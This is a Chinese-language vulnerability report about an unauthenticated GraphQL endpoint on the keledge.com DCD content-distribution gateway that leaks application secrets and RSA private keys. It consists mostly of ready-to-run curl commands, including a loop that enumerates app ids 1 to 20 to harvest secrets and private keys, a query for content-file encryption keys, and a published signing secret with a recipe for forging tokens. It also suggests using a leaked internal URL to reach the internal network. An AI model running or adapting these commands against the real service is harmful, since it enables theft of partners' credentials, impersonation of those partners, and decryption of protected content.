# DCD 数字内容发行平台 dcdgateway.keledge.com GraphQL app/query 非预期泄露应用密钥与 RSA 私钥

## 前置条件
- 无需任何账号 / 登录态 / 有效 accessToken。实测 token=x 即可通过（网关未校验签名）。
- 目标：`https://dcdgateway.keledge.com/transfer/dcd/php/graphql`
- 固定参数：`BridgePlatformName=aqrcloud_web`、`appid=142`、`apiversion=1.0`、`platform=web`

## 复现（curl，query 需 URL 编码）
```bash
curl -sk 'https://dcdgateway.keledge.com/transfer/dcd/php/graphql' \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data-urlencode 'operationName=' \
  --data-urlencode 'query=query{app(id:"1"){Id Title Secret RSAPrivateKey RSAPublicKey TransferUrl NotifyUrl}}' \
  --data-urlencode 'variables={}' \
  --data 'BridgePlatformName=aqrcloud_web&appid=142&apiversion=1.0&platform=web&Nonce=<uuid>&timestamp=<utc>&token=x'
```

## 判据（有回显才算命中）
- `HTTP 200`，body 含 `"Success":true` 且 `Data.app` 含 `Secret` / `RSAPrivateKey`。
- 例：`{"Success":true,"Data":{"app":{"Id":"1","Secret":"<REDACTED>","RSAPrivateKey":"-----BEGIN RSA PRIVATE KEY-----...","TransferUrl":"http://bridge.keledge.com/transfer"}}}`

## 扩展枚举
```bash
# 枚举 app id=1..20，命中 17 个应用（出版社/平台对接方），收集 Secret/RSAPrivateKey/TransferUrl/NotifyUrl
for i in $(seq 1 20); do
  curl -sk 'https://dcdgateway.keledge.com/transfer/dcd/php/graphql' \
    -H 'Content-Type: application/x-www-form-urlencoded' \
    --data-urlencode 'operationName=' \
    --data-urlencode "query=query{app(id:\"$i\"){Id Title Secret RSAPrivateKey RSAPublicKey TransferUrl NotifyUrl}}" \
    --data-urlencode 'variables={}' \
    --data 'BridgePlatformName=aqrcloud_web&appid=142&apiversion=1.0&platform=web&Nonce=<uuid>&timestamp=<utc>&token=x'
done

# 内容文件加密密钥
curl -sk 'https://dcdgateway.keledge.com/transfer/dcd/php/graphql' \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data-urlencode 'operationName=' \
  --data-urlencode 'query=query{content(id:"1145421289867968512"){DataFile{Secret}}}' \
  --data-urlencode 'variables={}' \
  --data 'BridgePlatformName=aqrcloud_web&appid=142&apiversion=1.0&platform=web&Nonce=<uuid>&timestamp=<utc>&token=x'
```

## 价值与影响
- 17 个应用的明文 API Secret 与约 11 个完整 RSA 私钥（PEM），可冒充对接方调用 DCD 网关 / 解密交互内容。
- app#2 的 TransferUrl=http://bridge.keledge.com/transfer 泄露内部网桥地址，可进一步打内网。
- 交叉印证：app#1 Secret 与 phei.keledge.com config.js 中的值一致，证明泄露密钥真实有效。

## 失败常见原因
1. query 必须 URL 编码（花括号 `%7B...%7D`），否则 GraphQL 解析失败。
2. body 必须 `application/x-www-form-urlencoded`；用 JSON body 会被网关拒。
3. 若网关恢复签名校验，需用公开 Aqrsecret `61SHIxcS5SLoPfJTUVvUGSxHXV1DNlqZ` 按 `Token=SHA1(排序k=v+secret)` 伪造（见知识库 DCD 网关签名算法条目）。
4. id 越界或字段名拼错 → `Data.app` 为 null，属正常无该记录，不是失败。